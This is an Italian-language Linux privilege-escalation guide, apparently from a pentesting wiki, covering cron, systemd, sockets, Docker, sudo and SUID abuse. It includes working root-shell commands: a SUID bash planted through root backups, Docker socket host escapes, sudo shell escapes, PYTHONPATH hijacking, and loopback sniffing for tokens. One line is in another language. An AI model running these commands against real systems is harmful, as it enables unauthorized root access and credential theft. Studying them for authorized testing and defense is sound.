Puoi monitorare i processi per cercare quelli eseguiti ogni 1, 2 o 5 minuti. Potresti riuscire a sfruttarli per aumentare i privilegi.

Ad esempio, per **monitorare ogni 0,1 s per 1 minuto**, **ordinare i comandi eseguiti meno spesso** ed eliminare quelli eseguiti più frequentemente, puoi fare così:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Puoi anche usare** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (monitorerà e mostrerà ogni processo avviato).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Backup eseguiti come root che preservano i bit di modalità impostati dall’attaccante (pg_basebackup)

Se un cron di proprietà di root esegue `pg_basebackup` (o qualsiasi copia ricorsiva) su una directory del database in cui puoi scrivere, puoi inserire un **binario SUID/SGID** che verrà ricopiato come **root:root** con gli stessi bit di modalità nell’output del backup.<sup>[[26]](#references)</sup>

Flusso di individuazione tipico (come utente DB con privilegi limitati):
- Usa `pspy` per individuare un cron di root che esegue qualcosa del genere`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` ogni minuto.
- Verifica che tu possa scrivere nel cluster sorgente (ad es. `/var/lib/postgresql/14/main`) e che la destinazione (`/opt/backups/current`) diventi di proprietà di root dopo l’esecuzione del processo.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Funziona perché `pg_basebackup` preserva i bit di modalità dei file quando copia il cluster; se eseguito da root, i file di destinazione ereditano **la proprietà di root e i bit SUID/SGID scelti dall’attaccante**. Qualsiasi routine simile di backup/copia con privilegi elevati che mantenga i permessi e scriva in una posizione eseguibile è vulnerabile.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Job cron invisibili

È possibile creare un job cron **inserendo un ritorno a capo dopo un commento** (senza carattere di nuova riga); il job cron funzionerà comunque. Esempio (nota il carattere di ritorno a capo):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Per rilevare questo tipo di voce nascosta, esamina i file cron con strumenti che mostrano i caratteri di controllo:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Servizi

### <span class="translation-source-anchor" id="writable-service-files"></span>File _.service_ scrivibili

Verifica se puoi scrivere in un qualsiasi file `.service`; se sì, **potresti modificarlo** in modo che **esegua** la tua **backdoor quando il** servizio viene **avviato**, **riavviato** o **arrestato** (potresti dover aspettare il riavvio della macchina).\
Ad esempio, crea la tua backdoor all’interno del file .service con **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Binari di servizio scrivibili

Ricorda che, se hai **permessi di scrittura sui binari eseguiti dai servizi**, puoi sostituirli con delle backdoor, che verranno eseguite quando i servizi saranno avviati di nuovo.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH di systemd: percorsi relativi

Puoi visualizzare il PATH usato da **systemd** con:

```bash
systemctl show-environment
```

Se scopri di poter **scrivere** in una delle directory del PATH, potresti riuscire a **escalare i privilegi**. Cerca **percorsi relativi usati nei file di configurazione dei servizi** , ad esempio:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Quindi crea un **eseguibile** con lo **stesso nome del binario indicato nel percorso relativo** nella directory del PATH di systemd in cui puoi scrivere; quando al servizio viene richiesto di eseguire l’azione vulnerabile (**Avvio**, **Arresto**, **Ricarica**), la tua **backdoor verrà eseguita** (gli utenti non privilegiati di solito non possono avviare/arrestare i servizi, ma verifica se puoi usare `sudo -l`).

**Scopri di più sui servizi con `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Timer**

I **timer** sono file unit di systemd il cui nome termina con `**.timer**` e che controllano file `**.service**` o eventi. I **timer** possono essere usati in alternativa a cron: supportano nativamente eventi basati sull’ora di calendario e sul tempo monotono e possono essere eseguiti in modo asincrono.

Puoi elencare tutti i timer con:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Timer scrivibili

Se puoi modificare un timer, puoi fargli eseguire alcune unità di systemd.unit (come un `.service` o un `.target`)

```bash
Unit=backdoor.service
```

Nella documentazione puoi leggere cos'è l'unità:

> L'unità da attivare quando scade questo timer. L'argomento è il nome di un'unità, il cui suffisso non è ".timer". Se non specificato, il valore predefinito è un servizio con lo stesso nome dell'unità timer, escluso il suffisso. (Vedi sopra.) È consigliabile che il nome dell'unità attivata e quello dell'unità timer siano identici, fatta eccezione per il suffisso.

Pertanto, per abusare di questa autorizzazione dovresti:

- Trovare un'unità di systemd (come un `.service`) che **esegua un binario scrivibile**
- Trovare un'unità di systemd che **esegua un percorso relativo** e avere **privilegi di scrittura** su **PATH di systemd** (per impersonare quell'eseguibile)

**Scopri di più sui timer con `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Abilitazione dei timer**

Per abilitare un timer servono i privilegi di root e bisogna eseguire:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Nota: il **timer** viene **attivato** creando un collegamento simbolico a esso in `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Socket

I socket di dominio Unix (UDS) consentono la **comunicazione tra processi** , sulla stessa macchina o su macchine diverse, nell'ambito di modelli client-server. Utilizzano file descrittori standard Unix per la comunicazione tra computer e vengono configurati tramite file `.socket`.<sup>[[14]](#references)</sup>

I socket possono essere configurati usando file `.socket`.

**Scopri di più sui socket con `man systemd.socket`.** In questo file è possibile configurare diversi parametri interessanti:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Queste opzioni sono diverse, ma in sintesi servono a **indicare dove il socket si metterà in ascolto** (il percorso del file socket AF_UNIX, l'indirizzo IPv4/6 e/o il numero di porta su cui mettersi in ascolto e così via)
- `Accept`: accetta un argomento booleano. Se **true**, viene avviata un'**istanza del servizio per ogni connessione in ingresso** e le viene passato solo il socket della connessione. Se **false**, tutti i socket in ascolto **vengono passati all'unità di servizio avviata** e viene avviata una sola unità di servizio per tutte le connessioni. Questo valore viene ignorato per i socket datagram e le FIFO, nei quali una singola unità di servizio gestisce sempre tutto il traffico in ingresso. **Il valore predefinito è false**. Per ragioni di prestazioni, è consigliabile scrivere i nuovi daemon in modo che siano compatibili con `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: accettano una o più righe di comando, che vengono **eseguite prima** o **dopo** che i **socket**/le FIFO in ascolto siano **creati** e associati, rispettivamente. Il primo token della riga di comando deve essere un nome file assoluto, seguito dagli argomenti del processo.
- `ExecStopPre`, `ExecStopPost`: **Comandi** aggiuntivi che vengono **eseguiti prima** o **dopo** che i socket in ascolto i **socket**/FIFO vengono **chiusi** e rimossi, rispettivamente.
- `Service`: Specifica il nome dell'unità **di servizio** **da attivare** in caso di **traffico in ingresso**. Questa impostazione è consentita solo per i socket con Accept=no. Per impostazione predefinita, viene usato il servizio con lo stesso nome del socket (sostituendone il suffisso). Nella maggior parte dei casi, non dovrebbe essere necessario usare questa opzione.

### <span class="translation-source-anchor" id="writable-socket-files"></span>File .socket modificabili

Se trovi un file `.socket` **modificabile** , puoi **aggiungere** all'inizio della sezione `[Socket]` qualcosa del genere: `ExecStartPre=/home/kali/sys/backdoor` e la backdoor verrà eseguita prima della creazione del socket. Pertanto, **probabilmente dovrai aspettare che la macchina venga riavviata.**\
_Nota che il sistema deve utilizzare la configurazione di quel file socket, altrimenti la backdoor non verrà eseguita_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Attivazione tramite socket + percorso dell'unità modificabile (creazione del servizio mancante)

Un'altra configurazione errata ad alto impatto è:

- un'unità socket con `Accept=no` e `Service=<name>.service`
- l'unità di servizio a cui fa riferimento è mancante
- un aggressore può scrivere in `/etc/systemd/system` (o in un altro percorso di ricerca delle unità)

In tal caso, l'aggressore può creare `<name>.service`, quindi inviare traffico al socket affinché systemd carichi ed esegua il nuovo servizio come root.

Procedura rapida:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Socket modificabili

Se **individui un socket scrivibile** (_qui parliamo di socket Unix, non dei file di configurazione `.socket`_), allora **puoi comunicare** con quel socket e forse sfruttare una vulnerabilità.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Enumerare i socket Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Connessione grezza

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Esempio di sfruttamento:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Socket HTTP

Nota che potrebbero esserci alcuni **socket in ascolto per richieste HTTP** (_non parlo dei file .socket, ma dei file che fungono da socket Unix_). Puoi verificarlo con:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Se il socket **risponde a una richiesta HTTP** , puoi **comunicare** con esso e magari **sfruttare una vulnerabilità**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Socket Docker modificabile

Il socket Docker, spesso presente in `/var/run/docker.sock`, è un file critico che deve essere protetto. Per impostazione predefinita, è accessibile in scrittura dall'utente `root` e dai membri del gruppo `docker`. L'accesso in scrittura a questo socket può consentire un'escalation dei privilegi. Ecco una spiegazione di come procedere e dei metodi alternativi nel caso in cui la CLI di Docker non sia disponibile.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Escalation dei privilegi con la CLI di Docker**

Se disponi dell'accesso in scrittura al socket di Docker, puoi effettuare un'escalation dei privilegi usando i seguenti comandi:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Questi comandi consentono di eseguire un container con accesso di root al file system dell'host.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Uso diretto dell'API di Docker**

Se la CLI di Docker non è disponibile, è comunque possibile sfruttare il socket di Docker usando HTTP grezzo sul socket Unix. La procedura più affidabile è:

- creare un container helper di lunga durata con la root dell'host montata in bind
- avviarlo
- creare un'istanza `exec` all'interno del container helper
- avviare l'istanza `exec` e leggere l'output tramite l'API

**Elencare le immagini Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Creare e avviare un container helper**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Creare un'istanza exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Avviare l'istanza exec e leggere l'output**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Questo metodo è in genere più affidabile che tentare di gestire manualmente `attach` con `socat` o `nc -U`. Una volta creato un container helper con `/:/host`, puoi usare ulteriori istanze `exec` per leggere file come `/host/root/...`, aggiungere chiavi SSH in `/host/root/.ssh` o modificare i file di avvio dell'host.

### <span class="translation-source-anchor" id="others"></span>Altri

Tieni presente che, se disponi dei permessi di scrittura sul socket di Docker perché sei **nel gruppo `docker`** , hai [**altri modi per effettuare un'escalation dei privilegi**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Se l'[**API di Docker è in ascolto su una porta** , potresti anche riuscire a comprometterla](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Scopri **altri modi per evadere dai container o sfruttare i runtime dei container per effettuare un'escalation dei privilegi** in:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Escalation dei privilegi con Containerd (ctr)

Se scopri di poter usare il comando **`ctr`** , leggi la pagina seguente, perché **potresti riuscire a sfruttarlo per effettuare un'escalation dei privilegi**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Escalation dei privilegi con **RunC**

Se scopri di poter usare il comando **`runc`** , leggi la pagina seguente: **potresti riuscire a sfruttarlo per aumentare i privilegi**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus è un sofisticato **sistema di comunicazione tra processi (IPC)** che consente alle applicazioni di interagire e condividere dati in modo efficiente. Progettato pensando ai moderni sistemi Linux, offre un framework robusto per diverse forme di comunicazione tra applicazioni.<sup>[[16]](#references)</sup>

Il sistema è versatile e supporta l'IPC di base, che migliora lo scambio di dati tra processi, in modo simile ai **socket di dominio UNIX avanzati**. Inoltre, consente di trasmettere eventi o segnali, favorendo una perfetta integrazione tra i componenti del sistema. Per esempio, un segnale del demone Bluetooth che indica una chiamata in arrivo può indurre un lettore musicale a disattivare l'audio, migliorando l'esperienza dell'utente. Inoltre, D-Bus supporta un sistema di oggetti remoti che semplifica le richieste di servizi e le invocazioni di metodi tra applicazioni, snellendo processi tradizionalmente complessi.

D-Bus utilizza un **modello di autorizzazione e negazione** e gestisce i permessi dei messaggi (chiamate di metodo, emissioni di segnali ecc.) in base all'effetto cumulativo delle regole di policy corrispondenti. Queste policy specificano le interazioni con il bus e possono consentire l'aumento dei privilegi sfruttando tali permessi.

Di seguito è riportato un esempio di policy in `/etc/dbus-1/system.d/wpa_supplicant.conf`, che specifica le autorizzazioni dell'utente root per possedere, inviare e ricevere messaggi da `fi.w1.wpa_supplicant1`.

Le policy prive di un utente o gruppo specificato si applicano universalmente, mentre le policy del contesto «default» si applicano a tutti i casi non coperti da altre policy specifiche.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Scopri qui come enumerare e sfruttare una comunicazione D-Bus:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Rete**

È sempre interessante enumerare la rete e determinare la posizione della macchina.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Enumerazione generica

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Se una voce attiva in `/etc/inetd.conf` esegue GNU Inetutils `telnetd` come root, controlla la versione del binario configurato e il listener locale, anche se la porta è associata solo all'interfaccia di loopback. GNU Inetutils dalla versione 1.9.3 alla 2.7 era affetto da un [bypass dell'autenticazione Telnet](https://seclists.org/oss-sec/2026/q1/89) che consentiva al valore `USER` fornito dal client di raggiungere `login -f` (CVE-2026-24061). Un processo o una stringa di versione costituisce un indizio: prima di considerare il sistema esposto, verifica lo stato delle patch del fornitore e il demone effettivamente in esecuzione. La [guida a Telnet](../../../network-services-pentesting/pentesting-telnet.md) contiene ulteriori dettagli.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Verifica rapida del filtraggio del traffico in uscita

Se l'host può eseguire comandi ma le connessioni di callback non riescono, distingui rapidamente i filtri DNS, di trasporto, proxy e di routing:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Porte aperte

Controlla sempre i servizi di rete in esecuzione sulla macchina con cui non eri riuscito a interagire prima di accedervi:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Classifica i listener in base all'indirizzo di bind:

- `0.0.0.0` / `[::]`: esposti su tutte le interfacce locali.
- `127.0.0.1` / `::1`: solo locale (buoni candidati per tunnel/forwarding).
- IP interni specifici (ad es. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): in genere raggiungibili solo dalle reti interne.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Procedura di analisi dei servizi accessibili solo localmente

Quando comprometti un host, i servizi associati a `127.0.0.1` diventano spesso raggiungibili per la prima volta dalla tua shell. Una rapida procedura locale è:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS come scanner di rete (modalità solo rete)

Oltre ai controlli PE locali, linPEAS può funzionare come scanner di rete dedicato. Utilizza i binari disponibili in `$PATH` (in genere `fping`, `ping`, `nc`, `ncat`) e non installa strumenti.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Se passi `-d`, `-p` o `-i` senza `-t`, linPEAS si comporta come uno scanner di rete puro (saltando il resto dei controlli di escalation dei privilegi).

### <span class="translation-source-anchor" id="sniffing"></span>Intercettazione

Verifica se puoi intercettare il traffico. In tal caso, potresti riuscire a recuperare alcune credenziali.

```
timeout 1 tcpdump
```

Controlli pratici rapidi:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

L'interfaccia loopback (`lo`) è particolarmente preziosa nel post-sfruttamento, perché molti servizi accessibili solo internamente vi espongono token/cookie/credenziali:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Cattura ora, analizza in seguito:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Utenti

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Enumerazione generica

Verifica **chi** sei, quali **privilegi** hai, quali **utenti** sono presenti nel sistema, quali possono **accedere** e quali hanno **privilegi di root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID elevato

Alcune versioni di Linux erano affette da un bug che consentiva agli utenti con **UID > INT_MAX** di aumentare i propri privilegi. Maggiori informazioni: [qui](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [qui](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) e [qui](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Sfruttalo** usando: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Gruppi

Verifica se sei **membro di un gruppo** che potrebbe concederti privilegi di root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Appunti

Verifica se negli appunti è presente qualcosa di interessante (se possibile)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Criteri delle password

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Password note

Se **conosci una password** dell’ambiente, **prova ad accedere come ciascun utente** usando quella password.

### <span class="translation-source-anchor" id="su-brute"></span>Brute force con su

Se non ti preoccupa generare molto rumore e sul computer sono presenti i binari `su` e `timeout`, puoi provare a forzare le password degli utenti con [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Anche [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) con il parametro `-a` prova a forzare le password degli utenti.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Abusi di PATH scrivibile

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Se scopri che puoi **scrivere in una cartella di $PATH** , potresti riuscire a scalare i privilegi **creando una backdoor nella cartella scrivibile** con il nome di un comando che verrà eseguito da un altro utente (idealmente root) e che **non viene caricato da una cartella che precede** la tua cartella scrivibile in $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO e SUID

Potresti avere l’autorizzazione a eseguire alcuni comandi con sudo oppure questi potrebbero avere il bit SUID impostato. Verificalo con:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Alcuni **comandi inaspettati consentono di leggere e/o scrivere file o persino di eseguire un comando**.<sup>[[8]](#references)</sup> Per esempio:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

La configurazione di sudo potrebbe consentire a un utente di eseguire alcuni comandi con i privilegi di un altro utente senza conoscerne la password.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

In questo esempio l’utente `demo` può eseguire `vim` come `root`; ora ottenere una shell è semplice: basta aggiungere una chiave SSH alla directory di root oppure avviare `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Confronto Bash senza virgolette in uno script sudo

In Bash, il lato destro di `[[ "$protected" == $candidate ]]` è un pattern. Se uno script sudo eseguibile come root assegna `candidate` a partire da un file controllato da chi lo invoca, un valore come `prefix*` può corrispondere all’inizio di una stringa protetta. Percorsi di successo ed errore diversi possono quindi rivelare un prefisso tramite un oracolo. Se si intende effettuare un confronto letterale, racchiudere tra virgolette il lato destro (`[[ "$protected" == "$candidate" ]]`). Prima di considerare sfruttabile un confronto senza virgolette, esamina gli argomenti effettivi di sudo, la provenienza dei dati in ingresso e il comportamento osservabile dei rami. Il [manuale di GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) definisce questo comportamento dei pattern.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>File di progetto di PrusaSlicer con sudo

Un’assegnazione sudo senza restrizioni e con privilegi di root per `prusaslicer` o `prusa-slicer` merita una verifica se chi la invoca può scegliere il progetto `.3mf` da elaborare. Un progetto può includere uno script di post-elaborazione eseguito all’esportazione del G-code; i progetti appositamente creati potevano eseguire comandi tramite PrusaSlicer fino alla versione 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Prima di concludere che il confine dei privilegi sia aggirabile, verifica la regola sudo effettiva, la versione del binario e le patch del fornitore, la provenienza del progetto e se il percorso di esportazione pertinente viene eseguito. Un argomento di progetto fisso o una policy `NOEXEC` effettiva può cambiare l’esito. La sola presenza dello slicer installato non dimostra l’esistenza di un percorso di escalation dei privilegi.

### SETENV

Questa direttiva consente all’utente di **impostare una variabile d’ambiente** durante l’esecuzione di un programma:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Questo esempio, **basato sulla macchina HTB Admirer**, era **vulnerabile** al **dirottamento di PYTHONPATH** , che permetteva di caricare una libreria Python arbitraria durante l’esecuzione dello script come root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Avvelenamento di `__pycache__` / `.pyc` scrivibili negli import Python consentiti da sudo

Se uno **script Python consentito da sudo** importa un modulo la cui directory del pacchetto contiene una **`__pycache__` scrivibile**, potresti riuscire a sostituire il file `.pyc` memorizzato nella cache ed eseguire codice come utente privilegiato al successivo import.<sup>[[30]](#references)</sup>

- Kial tio funkcias:
  - CPython memorizza le cache del bytecode in `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - L’interprete convalida l’**intestazione** (metadati di magic + timestamp/hash associati al sorgente), quindi esegue l’oggetto codice serializzato memorizzato dopo l’intestazione.
  - Se puoi **eliminare e ricreare** il file memorizzato nella cache perché la directory è scrivibile, puoi sostituire anche un file `.pyc` di proprietà di root ma non scrivibile.
- Percorso tipico:
  - `sudo -l` mostra uno script Python o un wrapper che puoi eseguire come root.
  - Lo script importa un modulo locale da `/opt/app/`, `/usr/local/lib/...` e così via.
  - La directory `__pycache__` del modulo importato è scrivibile dal tuo utente o da chiunque.

Ricognizione rapida:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Se puoi esaminare lo script privilegiato, individua i moduli importati e il relativo percorso della cache:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
